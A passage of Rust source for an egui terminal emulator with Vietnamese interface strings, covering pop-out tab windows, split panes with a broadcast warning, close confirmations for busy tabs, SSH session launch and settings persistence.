            let ev = crate::kit::popup_window(ctx, p, popup_key(key), "terminal", &title, |ui| {
                if let Some(t) = slot.take() {
                    slot = Some(self.popup_body(ui, p, t, &mut find, &mut want_focus));
                }
            });
            let Some(tab) = slot else { continue };
            let pt = PopTab { key, tab, find, want_focus };
            if ev == crate::kit::PopupEvent::Open {
                keep.push(pt);
            } else {
                back.push(pt);
            }
        }
        keep.append(&mut self.popped);
        self.popped = keep;
        for pt in back {
            self.dock(pt);
        }
    }

    /// One popped-out tab's window: the find bar and the terminal, drawn by the same code as in
    /// the main window. The session sits at the end of `tabs` while it is drawn (with this
    /// window's find and focus swapped in) and is handed back after.
    fn popup_body(&mut self, ui: &mut egui::Ui, p: &Palette, t: Session, find: &mut Option<Find>, want_focus: &mut bool) -> Session {
        let ctx = ui.ctx().clone();
        let (main_active, main_closed_all) = (self.active, self.closed_all);
        let main_find = std::mem::replace(&mut self.find, find.take());
        let main_focus = std::mem::replace(&mut self.want_focus, std::mem::take(want_focus));
        self.in_popup = true;
        self.tabs.push(t);
        let idx = self.tabs.len() - 1;
        self.active = idx;
        let id = self.tabs[idx].id;
        {
            // In view: no unseen mark or bell; a long command that finished while this window
            // was in the background still says so.
            let window_focused = ctx.input(|i| i.focused);
            let mut g = self.tabs[idx].parser.lock().unwrap();
            let cb = g.callbacks_mut();
            if let Some((cmd, ok, d)) = cb.note.take() {
                if !window_focused {
                    toast_note(&ctx, cmd, ok, d, self.flash);
                }
            }
            cb.unseen = None;
            cb.bell = false;
        }
        if ui.input_mut(|i| i.consume_key(egui::Modifiers::CTRL | egui::Modifiers::SHIFT, egui::Key::F)) {
            let f = self.find.get_or_insert_with(Find::default);
            f.focus = true;
            f.searched = None;
        }
        ui.spacing_mut().item_spacing.y = 0.0;
        self.find_bar(ui, p);
        let rect = ui.available_rect_before_wrap();
        ui.allocate_rect(rect, egui::Sense::hover());
        let focus_now = std::mem::take(&mut self.want_focus);
        let (restart, _) = self.pane(ui, p, &ctx, idx, rect, focus_now, None);
        if self.export == Some(id) {
            self.export = None;
            export_tab(&ctx, &self.tabs[idx]);
        }
        if self.paste_ask.as_ref().is_some_and(|a| a.tab == id) {
            // Shown in this window: the paste is for its terminal.
            self.paste_ui(&ctx, p);
        }
        if restart {
            let (prof, cwd) = (self.tabs[idx].profile.clone(), self.tabs[idx].cur_dir());
            // Only a shell that started takes the exited one's place, in the same window.
            if self.spawn_profile(&ctx, prof, cwd) {
                if let Some(mut s) = self.tabs.pop() {
                    let old = &self.tabs[idx];
                    (s.name, s.color) = (old.name.clone(), old.color);
                    *s.pop_vp.lock().unwrap() = *old.pop_vp.lock().unwrap();
                    self.tabs[idx] = s;
                }
            }
        }
        let t = self.tabs.remove(idx);
        *find = std::mem::replace(&mut self.find, main_find);
        *want_focus = std::mem::replace(&mut self.want_focus, main_focus);
        (self.active, self.closed_all) = (main_active, main_closed_all);
        self.in_popup = false;
        t
    }

    /// Moves tab `id` into its own window (its shell keeps running).
    fn pop_out(&mut self, id: u64) {
        let Some(i) = self.tabs.iter().position(|t| t.id == id) else { return };
        let order: Vec<u64> = self.tabs.iter().map(|t| t.id).collect();
        let active = active_after_close(&order, self.active, &[id]);
        let t = self.tabs.remove(i);
        self.active = active.min(self.tabs.len().saturating_sub(1));
        if self.rename.as_ref().is_some_and(|r| r.0 == id) {
            self.rename = None;
        }
        if self.split.is_some_and(|(a, b, _)| a == id || b == id) {
            self.split = None;
        }
        if let Some(ids) = self.close_ask.as_mut() {
            ids.retain(|x| *x != id);
        }
        *t.pop_vp.lock().unwrap() = Some(popup_vp(id));
        self.popped.push(PopTab { key: id, tab: t, find: None, want_focus: true });
        self.want_focus = true;
    }

    /// Puts a popped-out tab back in the tab strip, as the active tab.
    fn dock(&mut self, pt: PopTab) {
        *pt.tab.pop_vp.lock().unwrap() = None;
        self.tabs.push(pt.tab);
        self.active = self.tabs.len() - 1;
        self.closed_all = false;
        self.want_focus = true;
    }

    /// A paste waiting for a yes is for a tab of the main window (not a popped-out one).
    fn main_paste_ask(&self) -> bool {
        self.paste_ask.as_ref().is_some_and(|a| !self.popped.iter().any(|q| q.tab.id == a.tab))
    }

    /// A dialog of the main window is open: its keys are its own, the tab shortcuts (new, close,
    /// next tab, split, find) wait until it is gone.
    fn modal_open(&self) -> bool {
        self.snips.is_some() || self.ssh_form.is_some() || self.ssh_del_ask.is_some() || self.main_paste_ask() || self.prof_ed.is_some() || self.close_ask.is_some()
    }

    /// Takes the keyboard on the next frame (after moving to another window).
    pub fn focus(&mut self) {
        self.want_focus = true;
    }

    pub fn new() -> Self {
        let s: Option<Saved> = std::fs::read_to_string(saved_path()).ok().and_then(|t| serde_json::from_str(t.trim_start_matches('\u{feff}')).ok());
        let profiles = profiles();
        let custom = custom_cell().lock().unwrap().clone();
        let known = |k: &str| profiles.iter().any(|p| p.key == k) || custom.iter().any(|c| c.key == k);
        let default_profile = std::env::var("DEVSUITE_NATIVE_TERM_PROFILE").ok().or_else(|| s.as_ref().map(|s| s.profile.clone())).filter(|id| known(id)).unwrap_or_else(|| profiles[0].key.clone());
        Self {
            tabs: vec![],
            active: 0,
            profiles,
            font: s.as_ref().map(|s| s.font).unwrap_or(DEFAULT_FONT).clamp(9.0, 28.0),
            default_profile,
            error: None,
            next_id: 1,
            want_focus: true,
            demo: std::env::var("DEVSUITE_NATIVE_TERM_RUN").ok(),
            embedded: None,
            find: std::env::var("DEVSUITE_NATIVE_TERM_FIND").ok().map(|query| Find { query, ..Default::default() }),
            split: None,
            demo_split: std::env::var("DEVSUITE_NATIVE_TERM_SPLIT").is_ok(),
            demo_colors: match std::env::var("DEVSUITE_NATIVE_TERM_COLORS") {
                Ok(preset) => {
                    colors_cell().lock().unwrap().preset = preset;
                    true
                }
                Err(_) => false,
            },
            colors_open: false,
            colors_dirty: false,
            ssh_form: std::env::var("DEVSUITE_NATIVE_TERM_SSHFORM").ok().map(|_| (None, SshHost { port: 22, ..Default::default() })),
            rename: None,
            closed_all: false,
            menu_split: None,
            broadcast: false,
            snips: std::env::var_os("DEVSUITE_NATIVE_TERM_SNIPPETS").map(|_| SnipPalette { focus: true, ..Default::default() }),
            export: None,
            paste_warn: s.as_ref().is_none_or(|s| s.paste_warn),
            copy_on_select: s.as_ref().is_some_and(|s| s.copy_on_select),
            flash: s.as_ref().is_none_or(|s| s.flash),
            paste_ask: None,
            restore: s.as_ref().is_none_or(|s| s.restore),
            saved_tabs: s.as_ref().map(|s| s.tabs.clone()).unwrap_or_default(),
            saved_active: s.as_ref().map(|s| s.active_tab).unwrap_or(0),
            restored: false,
            prof_ed: std::env::var_os("DEVSUITE_NATIVE_TERM_PROFILES").map(|_| ProfileEditor::default()),
            drawn: Arc::new(AtomicU64::new(0)),
            close_ask: None,
            closed: vec![],
            ssh_del_ask: None,
            strip_seen: (0, 0, 0.0),
            popped: vec![],
            in_popup: false,
            pop_req: None,
            strip_right_w: 320.0,
            scrollback: scrollback_lines(s.as_ref().map(|s| s.scrollback).unwrap_or_else(default_scrollback)),
            zoom_acc: 0.0,
            close_on_exit: s.as_ref().is_some_and(|s| s.close_on_exit),
            close_req: None,
            split_ratio: 0.5,
            scroll_acc: 0.0,
            bar_grab: None,
            keys_taken: false,
            ssh_focus: true,
            demo_dialog: std::env::var("DEVSUITE_NATIVE_TERM_DIALOG").ok().filter(|_| std::env::var_os("DEVSUITE_NATIVE_SHOT").is_some()),
        }
    }

    /// A terminal for Code's bottom panel, starting in `dir`.
    pub fn embedded(dir: PathBuf) -> Self {
        let mut t = Self::new();
        t.embedded = Some(dir);
        t.next_id = 1 << 20;
        t.demo = None;
        // Code's panel opens in its project folder and leaves the Terminal tab's tabs alone.
        t.restored = true;
        t
    }

    pub fn is_empty(&self) -> bool {
        self.tabs.is_empty()
    }

    /// Closes the active tab, asking first when it is busy (the same confirmation as its own
    /// close button), so Code's panel button never kills a running command unasked.
    pub fn close_active(&mut self) {
        if let Some(id) = self.tabs.get(self.active.min(self.tabs.len().saturating_sub(1))).map(|t| t.id) {
            self.request_close(vec![id]);
        }
    }

    fn persist(&self, what: Changed) {
        // A screenshot run never writes the user's settings.
        if std::env::var_os("DEVSUITE_NATIVE_SHOT").is_some() {
            return;
        }
        // Read, change that one thing, write: the Terminal tab and Code's panel each loaded
        // font and profile at their start and must not write them back over the other's change.
        // No file, or one that does not parse: start from everything in memory (never from empty
        // lists, which would wipe the SSH connections, snippets and profiles), and keep a copy of
        // a broken file before it is replaced.
        let path = saved_path();
        let mut s = match std::fs::read_to_string(&path) {
            Ok(t) => match serde_json::from_str::<Saved>(t.trim_start_matches('\u{feff}')) {
                Ok(s) => s,
                Err(_) => {
                    let _ = std::fs::copy(&path, path.with_extension("json.bak"));
                    self.current_saved()
                }
            },
            Err(_) => self.current_saved(),
        };
        match what {
            Changed::Font => s.font = self.font,
            Changed::Profile => s.profile = self.default_profile.clone(),
            Changed::Ssh => s.ssh = ssh_cell().lock().unwrap().clone(),
            Changed::Colors => s.colors = colors(),
            Changed::Snippets => s.snippets = snippets_cell().lock().unwrap().clone(),
            Changed::Custom => s.custom = custom_cell().lock().unwrap().clone(),
            Changed::PasteWarn => s.paste_warn = self.paste_warn,
            Changed::CopyOnSelect => s.copy_on_select = self.copy_on_select,
            Changed::CloseOnExit => s.close_on_exit = self.close_on_exit,
            Changed::Flash => s.flash = self.flash,
            Changed::Restore => s.restore = self.restore,
            Changed::Scrollback => s.scrollback = self.scrollback,
            Changed::Tabs => {
                s.tabs = self.saved_tabs.clone();
                s.active_tab = self.saved_active;
            }
        }
        if let Ok(t) = serde_json::to_string(&s) {
            let _ = crate::theme::write_atomic(&saved_path(), &t);
        }
    }

    /// Every setting as this instance holds it now.
    fn current_saved(&self) -> Saved {
        Saved {
            font: self.font,
            profile: self.default_profile.clone(),
            ssh: ssh_cell().lock().unwrap().clone(),
            colors: colors(),
            snippets: snippets_cell().lock().unwrap().clone(),
            custom: custom_cell().lock().unwrap().clone(),
            paste_warn: self.paste_warn,
            copy_on_select: self.copy_on_select,
            close_on_exit: self.close_on_exit,
            flash: self.flash,
            restore: self.restore,
            tabs: self.saved_tabs.clone(),
            active_tab: self.saved_active,
            scrollback: self.scrollback,
        }
    }

    /// Closes the tabs `ids`, asking first when one of them is busy (a running command, a live
    /// SSH or AI session).
    fn request_close(&mut self, ids: Vec<u64>) {
        if ids.is_empty() {
            return;
        }
        if self.tabs.iter().any(|t| ids.contains(&t.id) && t.busy()) {
            self.close_ask = Some(ids);
        } else {
            self.close_ids(&ids);
        }
    }

    /// Closes the tabs `ids` now; the active tab stays the same one when it is not closed.
    /// Each is remembered for "Reopen closed tab".
    fn close_ids(&mut self, ids: &[u64]) {
        let order: Vec<u64> = self.tabs.iter().map(|t| t.id).collect();
        let active = active_after_close(&order, self.active, ids);
        let mut kept = vec![];
        for t in std::mem::take(&mut self.tabs) {
            if ids.contains(&t.id) {
                self.closed.push(ClosedTab { profile: t.profile.clone(), dir: t.cur_dir(), name: t.name.clone(), color: t.color });
                if self.closed.len() > 10 {
                    self.closed.remove(0);
                }
            } else {
                kept.push(t);
            }
        }
        self.tabs = kept;
        self.active = active.min(self.tabs.len().saturating_sub(1));
        if self.rename.as_ref().is_some_and(|r| ids.contains(&r.0)) {
            self.rename = None;
        }
        if self.tabs.is_empty() {
            self.closed_all = true;
        }
        self.want_focus = true;
    }

    /// Opens the tab closed last again: its shell, folder, name and colour.
    fn reopen_closed(&mut self, ctx: &egui::Context) {
        let Some(c) = self.closed.pop() else { return };
        let dir = if c.dir.is_dir() { c.dir.clone() } else { Self::home() };
        if self.spawn_profile(ctx, c.profile.clone(), dir) {
            if let Some(t) = self.tabs.last_mut() {
                t.name = c.name;
                t.color = c.color;
            }
        } else {
            self.closed.push(c);
        }
    }

    /// Moves tab `i` one place left (`-1`) or right (1); the active tab stays the same one.
    fn move_tab(&mut self, i: usize, step: i32) {
        let j = i as i64 + step as i64;
        if i >= self.tabs.len() || j < 0 || j as usize >= self.tabs.len() {
            return;
        }
        let act = self.tabs.get(self.active).map(|t| t.id);
        self.tabs.swap(i, j as usize);
        if let Some(a) = act.and_then(|a| self.tabs.iter().position(|t| t.id == a)) {
            self.active = a;
        }
    }

    /// The close confirmation: which tabs are busy and with what.
    fn close_ui(&mut self, ctx: &egui::Context, p: &Palette) {
        let Some(ids) = self.close_ask.clone() else { return };
        let busy: Vec<(String, String)> = self.tabs.iter().filter(|t| ids.contains(&t.id) && t.busy()).map(|t| {
            let (title, what) = (t.title(), t.busy_what());
            // A tab titled with its command: the shell's name beside it, not the command twice.
            (if title == what { t.profile.name.clone() } else { title }, what)
        }).collect();
        let n = self.tabs.iter().filter(|t| ids.contains(&t.id)).count();
        if n == 0 {
            // The tabs went away meanwhile (their shell restarted, Code closed them): nothing to ask.
            self.close_ask = None;
            return;
        }
        let mut act = 0; // 1 close, 2 cancel
        let r = egui::Modal::new(egui::Id::NULL.with("term-close-ask")).frame(egui::Frame::new().fill(p.bg).stroke(egui::Stroke::new(1.0, p.border)).corner_radius(10).inner_margin(18)).show(ctx, |ui| {
            ui.set_width(dialog_width(460.0, ctx.content_rect().width()));
            ui.horizontal(|ui| {
                crate::icons::show(ui, "alert", 16.0, WARN_AMBER);
                let title = if n > 1 { crate::i18n::tf(format!("Đóng {n} tab?")) } else { crate::i18n::t("Đóng tab?").to_string() };
                ui.label(RichText::new(title).family(crate::theme::semibold()).size(16.0).color(p.fg));
            });
            let why = if busy.len() == 1 { crate::i18n::t("Tab này vẫn đang chạy — đóng sẽ dừng lệnh hoặc ngắt phiên:") } else { crate::i18n::t("Những tab này vẫn đang chạy — đóng sẽ dừng lệnh hoặc ngắt phiên:") };
            ui.label(RichText::new(why).size(12.0).color(p.fg3));
            ui.add_space(8.0);
            egui::Frame::new().fill(p.bg2).stroke(egui::Stroke::new(1.0, p.border)).corner_radius(6).inner_margin(8).show(ui, |ui| {
                ui.set_width(ui.available_width());
                egui::ScrollArea::vertical().max_height(180.0).auto_shrink([false, true]).show(ui, |ui| {
                    for (title, what) in &busy {
                        ui.horizontal(|ui| {
                            // A long shell title never pushes the command out of the dialog.
                            let tw = (ui.available_width() * 0.4).max(60.0);
                            let short = crate::kit::elide(ui, title, tw, 13.0);
                            let tl = ui.label(RichText::new(&short).family(crate::theme::semibold()).color(p.fg));
                            if short != *title {
                                tl.on_hover_text(title.as_str());
                            }
                            let w = ui.available_width();
                            let what = crate::kit::elide(ui, what, w, 12.0);
                            ui.label(RichText::new(what).monospace().size(12.0).color(p.fg2));
                        });
                    }
                });
            });
            ui.add_space(12.0);
            ui.horizontal(|ui| {
                if crate::kit::danger_btn(ui, p, "x", crate::i18n::t("Đóng tab")).clicked() {
                    act = 1;
                }
                if crate::kit::btn(ui, p, "", crate::i18n::t("Huỷ")).clicked() {
                    act = 2;
                }
                ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                    ui.label(RichText::new(crate::i18n::t("Esc huỷ")).size(11.5).color(p.fg3));
                });
            });
        });
        if r.should_close() && act == 0 {
            act = 2;
        }
        match act {
            1 => {
                self.close_ask = None;
                self.close_ids(&ids);
            }
            2 => {
                self.close_ask = None;
                self.want_focus = true;
            }
            _ => {}
        }
    }

    /// Opens a new tab in `dir` (used by "Open terminal here" in other tools).
    pub fn open_in(&mut self, ctx: &egui::Context, dir: &Path) {
        let id = self.default_profile.clone();
        self.new_tab(ctx, &id, dir.to_path_buf());
    }

    /// The built-in profiles, then the user's own.
    fn profile_list(&self) -> Vec<Profile> {
        let mut v = self.profiles.clone();
        v.extend(custom_cell().lock().unwrap().iter().map(CustomProfile::to_profile));
        v
    }

    /// A new tab with profile `key` (the first profile if there is none such) in `cwd`, or in
    /// the profile's own start folder when it has one that exists.
    fn new_tab(&mut self, ctx: &egui::Context, key: &str, cwd: PathBuf) -> bool {
        let list = self.profile_list();
        let Some(p) = list.iter().find(|p| p.key == key).or(list.first()).cloned() else { return false };
        let cwd = p.dir.clone().filter(|d| d.is_dir()).unwrap_or(cwd);
        self.spawn_profile(ctx, p, cwd)
    }

    /// Opens an ssh session in a new tab (from the Linux tool). The password, if any, is typed
    /// by the user in the terminal.
    pub fn open_ssh(&mut self, ctx: &egui::Context, title: String, args: Vec<String>) {
        // The target (last argument) must never be read by ssh as an option.
        if let Some(why) = args.last().and_then(|t| ssh_target_problem(t)) {
            crate::kit::toast(ctx, crate::kit::Kind::Error, crate::i18n::t(why));
            return;
        }
        let exe = on_path("ssh.exe").map(|p| p.to_string_lossy().into_owned()).unwrap_or_else(|| system32(r"OpenSSH\ssh.exe"));
        let p = Profile { id: "ssh", key: "ssh".into(), name: title, exe, args, dir: None, env: vec![] };
        self.spawn_profile(ctx, p, Self::home());
    }

    /// Opens a tab; false (and the error shown) when the shell did not start.
    fn spawn_profile(&mut self, ctx: &egui::Context, p: Profile, cwd: PathBuf) -> bool {
        let size = self.tabs.get(self.active).map(|t| t.size).unwrap_or((30, 100));
        match Session::spawn(ctx, &p, &cwd, size, self.next_id, &self.drawn, self.scrollback) {
            Ok(s) => {
                self.next_id += 1;
                self.tabs.push(s);
                self.active = self.tabs.len() - 1;
                self.error = None;
                self.closed_all = false;
                self.want_focus = true;
                true
            }
            Err(e) => {
                self.error = Some(crate::i18n::tf(format!("Không mở được {}: {e}", p.name)));
                false
            }
        }
    }

    fn home() -> PathBuf {
        dirs::home_dir().unwrap_or_else(|| PathBuf::from("C:\\"))
    }

    /// Opens the tabs saved at the last run, each in its folder with its name and colour (the
    /// Terminal tab only, and never in a screenshot run).
    fn restore_tabs(&mut self, ctx: &egui::Context) {
        if self.embedded.is_some() || !self.restore || !self.tabs.is_empty() || self.demo.is_some() || std::env::var_os("DEVSUITE_NATIVE_SHOT").is_some() {
            return;
        }
        let list = self.profile_list();
        let keys: Vec<String> = list.iter().map(|p| p.key.clone()).collect();
        let active = read_saved().map(|s| s.active_tab).unwrap_or(0);
        for (key, dir, name, color) in restore_plan(&self.saved_tabs, &keys, &self.default_profile, &Self::home()) {
            let Some(p) = list.iter().find(|p| p.key == key).or(list.first()).cloned() else { continue };
            if self.spawn_profile(ctx, p, dir) {
                if let Some(t) = self.tabs.last_mut() {
                    t.name = name;
                    t.color = color;
                }
            }
        }
        if !self.tabs.is_empty() {
            self.active = active.min(self.tabs.len() - 1);
        }
    }

    /// Saves the shell tabs (profile, folder, name, colour) when they changed, for the next start.
    fn track_tabs(&mut self) {
        if self.embedded.is_some() || !self.restored || (self.tabs.is_empty() && self.error.is_some()) {
            return;
        }
        let shell = |t: &&Session| !matches!(t.profile.id, "ssh" | "agent");
        let now: Vec<SavedTab> = self.tabs.iter().chain(self.popped.iter().map(|q| &q.tab)).filter(shell).map(|t| SavedTab { profile: t.profile.key.clone(), dir: t.cur_dir().to_string_lossy().into_owned(), name: t.name.clone(), color: t.color }).collect();
        let active = self.tabs.iter().take(self.active + 1).filter(shell).count().saturating_sub(1);
        if now != self.saved_tabs || active != self.saved_active {
            self.saved_tabs = now;
            self.saved_active = active;
            if self.restore {
                self.persist(Changed::Tabs);
            }
        }
    }

    pub fn ui(&mut self, ui: &mut egui::Ui, p: &Palette) {
        let ctx = ui.ctx().clone();
        self.drawn.store(ctx.cumulative_frame_nr() + 1, Ordering::Relaxed);
        self.keys_taken = self.modal_open() || self.rename.is_some();
        if !self.restored {
            self.restored = true;
            self.restore_tabs(&ctx);
        }
        if self.tabs.is_empty() && self.popped.is_empty() && self.error.is_none() && !self.closed_all {
            let id = self.default_profile.clone();
            let dir = self.embedded.clone().unwrap_or_else(Self::home);
            self.new_tab(&ctx, &id, dir);
        }
        // Long commands that finished: a toast when the tab or the window was not in view.
        let window_focused = ctx.input(|i| i.focused);
        let act = self.tabs.get(self.active).map(|t| t.id);
        // Both halves of a split are in view.
        let shown_split = self.split.filter(|s| Some(s.0) == act || Some(s.1) == act);
        for t in &self.tabs {
            let seen = Some(t.id) == act || shown_split.is_some_and(|s| s.0 == t.id || s.1 == t.id);
            let mut g = t.parser.lock().unwrap();
            let cb = g.callbacks_mut();
            if let Some((cmd, ok, d)) = cb.note.take() {
                if !seen || !window_focused {
                    toast_note(&ctx, cmd, ok, d, self.flash);
                }
            }
            if seen {
                cb.unseen = None;
                cb.bell = false;
            }
        }
        // Tabs whose shell ended: closed on the notice's button, or by themselves (a setting).
        let asked = self.close_req.take();
        let ended: Vec<u64> = self.tabs.iter().filter(|t| t.done.load(Ordering::SeqCst) && (Some(t.id) == asked || (self.close_on_exit && t.exit_code() == Some(0)))).map(|t| t.id).collect();
        if !ended.is_empty() {
            self.close_ids(&ended);
        }
        // Nothing between the tab strip and what follows: the active tab is a piece of the pane.
        let gap = std::mem::take(&mut ui.spacing_mut().item_spacing.y);
        self.toolbar(ui, p, &ctx);
        ui.spacing_mut().item_spacing.y = gap;
        self.close_ui(&ctx, p);
        self.track_tabs();
        self.drops(ui, p, &ctx);
        if let Some(e) = &self.error {
            ui.add_space(gap);
            ui.label(RichText::new(e).color(crate::kit::bad_text(p)));
        }
        if self.tabs.is_empty() {
            self.empty_ui(ui, p, &ctx);
            return;
        }
        self.active = self.active.min(self.tabs.len() - 1);
        if let Some(cmd) = self.demo.take() {
            let t = &mut self.tabs[self.active];
            t.send(format!("{cmd}\r").as_bytes());
        }
        if let Some(which) = self.demo_dialog.take() {
            let tab = self.tabs[self.active].id;
            match which.as_str() {
                "paste" => self.paste_ask = Some(PasteAsk { tab, mirror: None, text: "cd D:/work/shop\ngit pull --rebase origin main\necho \"Đang chạy bản dựng thử nghiệm rất dài để xem hộp thoại cuộn ngang khi một dòng lệnh vượt quá bề rộng\"\nnpm ci\n".into(), dont_ask: false }),
                "close" => self.close_ask = Some(vec![tab]),
                "ssh-del" => self.ssh_del_ask = Some(0),
                "tabs" => {
                    let prof = self.tabs[self.active].profile.clone();
                    let dir = self.tabs[self.active].cur_dir();
                    for _ in 0..11 {
                        self.spawn_profile(&ctx, prof.clone(), dir.clone());
                    }
                }
                "profile" => self.prof_ed = Some(ProfileEditor { form: Some((None, CustomProfile { name: "Nushell".into(), exe: "nu.exe".into(), env: "NODE_ENV=development\nsai dòng".into(), ..Default::default() }, false)), focus: true, ..Default::default() }),
                "snippet" => self.snips = Some(SnipPalette { form: Some((None, Snippet::default())), focus: true, ..Default::default() }),
                _ => {}
            }
        }
        if !self.modal_open() && ui.input_mut(|i| i.consume_key(egui::Modifiers::CTRL | egui::Modifiers::SHIFT, egui::Key::F)) {
            let f = self.find.get_or_insert_with(Find::default);
            f.focus = true;
            f.searched = None;
        }
        // Toggles the palette; never opens it over another dialog.
        if self.embedded.is_none() && (self.snips.is_some() || !self.modal_open()) && ui.input_mut(|i| i.consume_key(egui::Modifiers::CTRL | egui::Modifiers::SHIFT, egui::Key::P)) {
            self.toggle_snips();
        }
        self.find_bar(ui, p);
        if std::mem::take(&mut self.demo_split) {
            self.split_active(&ctx, true);
        }
        // Split view: the active tab and its partner side by side (or one above the other).
        let act_id = self.tabs[self.active].id;
        let pos = |tabs: &[Session], id: u64| tabs.iter().position(|t| t.id == id);
        if let Some((a, b, _)) = self.split {
            if pos(&self.tabs, a).is_none() || pos(&self.tabs, b).is_none() {
                self.split = None;
            }
        }
        if self.split.is_none() {
            self.broadcast = false;
        }
        let pair = self.split.filter(|s| s.0 == act_id || s.1 == act_id).and_then(|s| Some((pos(&self.tabs, s.0)?, pos(&self.tabs, s.1)?, s.2)));
        // Alt+arrow: the keyboard goes to the other half (as in Windows Terminal). Only towards it:
        // an Alt+arrow with no pane that way is the shell's.
        if let Some((ia, ib, side)) = pair.filter(|_| !self.modal_open() && ctx.memory(|m| m.has_focus(egui::Id::NULL.with(("term", act_id))))) {
            let first = self.active == ia;
            let key = match (side, first) {
                (true, true) => egui::Key::ArrowRight,
                (true, false) => egui::Key::ArrowLeft,
                (false, true) => egui::Key::ArrowDown,
                (false, false) => egui::Key::ArrowUp,
            };
            if ui.input_mut(|i| !i.modifiers.shift && !i.modifiers.ctrl && i.consume_key(egui::Modifiers::ALT, key)) {
                self.active = if first { ib } else { ia };
                self.want_focus = true;
            }
        }
        // Broadcast input on: a warning band over the panes the whole time.
        if self.broadcast && pair.is_some() {
            let mut off = false;
            egui::Frame::new().fill(crate::kit::mix(p.panel, WARN_AMBER, 0.18)).stroke(egui::Stroke::new(1.0, crate::kit::mix(p.border, WARN_AMBER, 0.7))).inner_margin(egui::Margin::symmetric(10, 3)).show(ui, |ui| {
                ui.set_width(ui.available_width());
                ui.horizontal(|ui| {
                    crate::icons::show(ui, "alert", 14.0, WARN_AMBER);
                    // The button first (from the right), the warning cut to what is left: in a
                    // narrow window it never pushes the button out of view.
                    ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                        if crate::kit::btn(ui, p, "x", crate::i18n::t("Tắt gửi đồng thời")).clicked() {
                            off = true;
                        }
                        ui.with_layout(egui::Layout::left_to_right(egui::Align::Center), |ui| {
                            let warn = crate::i18n::t("Đang gửi phím tới CẢ HAI khung — mọi lệnh gõ vào sẽ chạy ở cả hai shell.");
                            // Cut text shows in full on hover (egui's truncate).
                            ui.add(egui::Label::new(RichText::new(warn).family(crate::theme::semibold()).color(p.fg)).truncate());
                        });
                    });
                });
            });
            if off {
                self.broadcast = false;
                self.want_focus = true;
            }
        }
        let rect = ui.available_rect_before_wrap();
        ui.allocate_rect(rect, egui::Sense::hover());
        let want_focus = std::mem::take(&mut self.want_focus);
        let mirror_ids = |s: &Self, i: usize| mirror_target(s.split, s.tabs[i].id, s.broadcast && pair.is_some()).and_then(|id| pos(&s.tabs, id));
        let panes: Vec<(usize, egui::Rect)> = match pair {
            Some((ia, ib, side)) => {
                let gap = 3.0;
                let (r1, r2) = if side {
                    let m = split_at(rect.left(), rect.right(), self.split_ratio).round();
                    (egui::Rect::from_min_max(rect.min, egui::pos2(m - gap, rect.bottom())), egui::Rect::from_min_max(egui::pos2(m + gap, rect.top()), rect.max))
                } else {
                    let m = split_at(rect.top(), rect.bottom(), self.split_ratio).round();
                    (egui::Rect::from_min_max(rect.min, egui::pos2(rect.right(), m - gap)), egui::Rect::from_min_max(egui::pos2(rect.left(), m + gap), rect.max))
                };
                ui.painter().rect_filled(rect, 0.0, p.border);
                vec![(ia, r1), (ib, r2)]
            }
            None => vec![(self.active, rect)],
        };
        let split_on = panes.len() > 1;
        let cur = self.active;
        let (mut restart_idx, mut focus_idx) = (None, None);
        for (i, r) in panes {
            let mirror = mirror_ids(self, i);
            let (rs, foc) = self.pane(ui, p, &ctx, i, r, want_focus && i == cur, mirror);
            if rs {
                restart_idx = Some(i);
            }
            if foc {
                focus_idx = Some(i);
            }
            if split_on && i == cur {
                ui.painter().hline(r.x_range(), r.top() + 1.0, egui::Stroke::new(2.0, p.accent));
            }
            if mirror.is_some() {
                // Broadcast: both panes framed in amber, so it is never on unnoticed.
                ui.painter().rect_stroke(r.shrink(1.0), 0.0, egui::Stroke::new(2.0, WARN_AMBER.gamma_multiply(0.85)), egui::StrokeKind::Inside);
            }
        }
        if let Some((_, _, side)) = pair {
            // The divider: dragged to share the room out, double-clicked for halves again.
            let m = if side { split_at(rect.left(), rect.right(), self.split_ratio) } else { split_at(rect.top(), rect.bottom(), self.split_ratio) }.round();
            let bar = if side { egui::Rect::from_x_y_ranges(m - 3.0..=m + 3.0, rect.y_range()) } else { egui::Rect::from_x_y_ranges(rect.x_range(), m - 3.0..=m + 3.0) };
            let d = ui.interact(bar.expand(1.0), egui::Id::NULL.with(("term-divider", self.embedded.is_some())), egui::Sense::click_and_drag());
            let d = d.on_hover_and_drag_cursor(if side { egui::CursorIcon::ResizeHorizontal } else { egui::CursorIcon::ResizeVertical });
            if d.hovered() || d.dragged() {
                ui.painter().rect_filled(if side { bar.shrink2(egui::vec2(2.0, 0.0)) } else { bar.shrink2(egui::vec2(0.0, 2.0)) }, 0.0, p.accent);
            }
            let want = if d.double_clicked() {
                Some(0.5)
            } else if d.dragged() {
                let (lo, len) = if side { (rect.left(), rect.width()) } else { (rect.top(), rect.height()) };
                d.interact_pointer_pos().filter(|_| len > 1.0).map(|at| (((if side { at.x } else { at.y }) - lo) / len).clamp(0.05, 0.95))
            } else {
                None
            };
            if let Some(r) = want.filter(|r| *r != self.split_ratio) {
                self.split_ratio = r;
                ctx.request_repaint();
            }
            if d.drag_stopped() || d.clicked() {
                self.want_focus = true;
            }
        }
        if let Some(id) = self.export.take() {
            if let Some(t) = self.tabs.iter().find(|t| t.id == id) {
                export_tab(&ctx, t);
            }
        }
        self.snips_ui(&ctx, p);
        if self.main_paste_ask() {
            self.paste_ui(&ctx, p);
        }
        if let Some(i) = focus_idx {
            self.active = i;
        }
        if let Some(side) = self.menu_split.take() {
            self.split_active(&ctx, side);
        }
        if let Some(i) = restart_idx {
            let (prof, cwd, old) = (self.tabs[i].profile.clone(), self.tabs[i].cur_dir(), self.tabs[i].id);
            // Only a shell that started takes the exited tab's place; else the tab stays as it is.
            if self.spawn_profile(&ctx, prof, cwd) {
                if let Some(mut s) = self.tabs.pop() {
                    let new_id = s.id;
                    // The tab keeps the name and colour the user gave it.
                    (s.name, s.color) = (self.tabs[i].name.take(), self.tabs[i].color);
                    self.tabs[i] = s;
                    self.active = i;
                    if let Some(sp) = self.split.as_mut() {
                        if sp.0 == old {
                            sp.0 = new_id;
                        }
                        if sp.1 == old {
                            sp.1 = new_id;
                        }
                    }
                }
            }
        }
    }

    /// No tab open (the user closed the last one, or the shell did not start): what to do next.
    fn empty_ui(&mut self, ui: &mut egui::Ui, p: &Palette, ctx: &egui::Context) {
        let mut open: Option<String> = None;
        let list = self.profile_list();
        let default_name = list.iter().find(|pr| pr.key == self.default_profile).map(|pr| pr.name.clone()).unwrap_or_default();
